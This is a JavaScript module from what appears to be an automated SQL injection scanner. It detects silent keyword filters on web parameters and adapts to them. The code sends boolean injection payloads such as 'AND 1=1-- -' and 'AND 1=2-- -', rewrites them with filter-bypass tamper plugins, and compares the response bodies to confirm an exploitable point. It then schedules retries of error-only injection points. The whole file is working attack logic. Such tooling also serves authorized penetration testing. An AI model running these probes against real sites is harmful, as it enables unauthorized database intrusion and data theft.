import { buildInjectionRequest } from '../../engine/injection.js';
import { stripEchoedPayload } from '../../engine/echoStrip.js';
import { applyTampers } from '../tamper/applyTampers.js';
import { chunkSimilarity } from '../statsHelper.js';

const FILTER_BYPASS_PLUGINS = ['keywordinterleave', 'dash2hash'];
const MAX_FILTER_PROBE_POINTS = 3;
const SIMILARITY_LIMIT = 0.85;

/** @param {any} response @param {string} payload @returns {string} */
function normalizedBody(response, payload) {
  return String(stripEchoedPayload(response?.data, payload) ?? '')
    .replace(/\s+/g, ' ')
    .trim();
}

/** @param {any} httpClient @param {any} target @param {any} point @param {string} value @param {any} config @param {number} timeoutMs @returns {Promise<any|null>} */
async function sendProbeRequest(httpClient, target, point, value, config, timeoutMs) {
  const request = buildInjectionRequest(target, point, value);
  try {
    return await httpClient.request({ ...request, timeoutMs, retry: 0, cookieJar: config.cookieJar !== false });
  } catch {
    return null;
  }
}

/** @param {any} response @returns {boolean} */
function usableProbeResponse(response) {
  return !!response && response.status >= 200 && response.status < 300;
}

/** @param {any} trueA @param {any} falseA @param {any} trueB @param {any} falseB @param {string} truePayload @param {string} falsePayload @returns {{valid:boolean,similarity:number}} */
function stableAndDistinct(trueA, falseA, trueB, falseB, truePayload, falsePayload) {
  const trueBodyA = normalizedBody(trueA, truePayload);
  const falseBodyA = normalizedBody(falseA, falsePayload);
  const trueBodyB = normalizedBody(trueB, truePayload);
  const falseBodyB = normalizedBody(falseB, falsePayload);
  const trueStable = chunkSimilarity(trueBodyA, trueBodyB) >= SIMILARITY_LIMIT;
  const falseStable = chunkSimilarity(falseBodyA, falseBodyB) >= SIMILARITY_LIMIT;
  const firstDifferent = chunkSimilarity(trueBodyA, falseBodyA) < SIMILARITY_LIMIT;
  const secondDifferent = chunkSimilarity(trueBodyB, falseBodyB) < SIMILARITY_LIMIT;
  return {
    valid: trueStable && falseStable && firstDifferent && secondDifferent,
    similarity: Math.max(chunkSimilarity(trueBodyA, falseBodyA), chunkSimilarity(trueBodyB, falseBodyB)),
  };
}

/**
 * 静默关键词过滤探针：原始 AND/-- 探针触发 5xx，但双写链的真假探针均 2xx 且稳定显著不同。
 * 只有同时满足这些条件才返回证据，避免仅凭 5xx 对所有点盲重跑。
 * @returns {Promise<object|null>}
 */
export async function probeSilentKeywordFilter({ httpClient, target, point, config = {}, timeoutMs = 6000 }) {
  const boundary = String(point.boundary ?? '');
  if (!httpClient || !target || !point || !boundary) return null;
  const cfg = /** @type {any} */ (config || {});
  const orig = point.originalValue || '1';
  const rawValue = `${orig}${boundary} AND 1=1-- -`;
  const trueValue = `${orig}${boundary} AND 1=1-- -`;
  const falseValue = `${orig}${boundary} AND 1=2-- -`;
  const tamperCtx = { config: cfg, dbms: point.dbms || cfg.dbms };
  const truePayload = applyTampers(trueValue, tamperCtx, FILTER_BYPASS_PLUGINS);
  const falsePayload = applyTampers(falseValue, tamperCtx, FILTER_BYPASS_PLUGINS);
  const send = (value) => sendProbeRequest(httpClient, target, point, value, cfg, timeoutMs);
  const raw = await send(rawValue);
  if (!raw || raw.status < 500 || raw.status > 599) return null;
  const [trueA, falseA, trueB, falseB] = await Promise.all([
    send(truePayload), send(falsePayload), send(truePayload), send(falsePayload),
  ]);
  if (![trueA, falseA, trueB, falseB].every(usableProbeResponse)) return null;
  const comparison = stableAndDistinct(trueA, falseA, trueB, falseB, truePayload, falsePayload);
  if (!comparison.valid) return null;
  return {
    point,
    plugins: [...FILTER_BYPASS_PLUGINS],
    rawStatus: raw.status,
    similarity: comparison.similarity,
    evidence: 'raw keyword probe 5xx; double-write true/false probes stable and distinct',
  };
}

/** @param {{points:any[],foundByPoint:Map<string,any>,httpClient:any,target:any,config?:object,timeoutMs?:number}} options @returns {Promise<object|null>} */
async function findSilentFilterProbe({ points, foundByPoint, httpClient, target, config, timeoutMs }) {
  const candidates = points.filter((point) => !foundByPoint.has(point.id)).slice(0, MAX_FILTER_PROBE_POINTS);
  for (const point of candidates) {
    const probe = await probeSilentKeywordFilter({ httpClient, target, point, config, timeoutMs });
    if (probe) return probe;
  }
  return null;
}

/** @param {Map<string,any>} foundByPoint @returns {any[]} */
function errorOnlyCandidates(foundByPoint) {
  return [...foundByPoint.values()]
    .filter((entry) => entry.found.some((hit) => hit.technique === 'error'))
    .filter((entry) => !entry.found.some((hit) => hit.technique === 'union' || hit.technique === 'boolean'))
    .map((entry) => entry.point);
}

/** @param {{enabled:boolean,fiveXx:number,points:any[],foundByPoint:Map<string,any>,httpClient:any,target:any,config?:object,timeoutMs?:number}} options @returns {Promise<object>} */
export async function planFilterAdaptive({
  enabled,
  fiveXx,
  points,
  foundByPoint,
  httpClient,
  target,
  config = {},
  timeoutMs = 6000,
}) {
  if (!enabled || fiveXx <= 0) {
    return { triggered: false, retryPoints: [], probePoint: null, evidence: null, errorOnlyPoints: [] };
  }
  const errorOnlyPoints = errorOnlyCandidates(foundByPoint);
  if (errorOnlyPoints.length) {
    return {
      triggered: true,
      retryPoints: errorOnlyPoints,
      probePoint: errorOnlyPoints[0] || null,
      evidence: { mode: 'errorOnly' },
      errorOnlyPoints,
    };
  }
  const probe = await findSilentFilterProbe({ points, foundByPoint, httpClient, target, config, timeoutMs });
  if (!probe) {
    return { triggered: false, retryPoints: [], probePoint: null, evidence: null, errorOnlyPoints };
  }
  return { triggered: true, retryPoints: [probe.point], probePoint: probe.point, evidence: probe, errorOnlyPoints };
}

export default planFilterAdaptive;
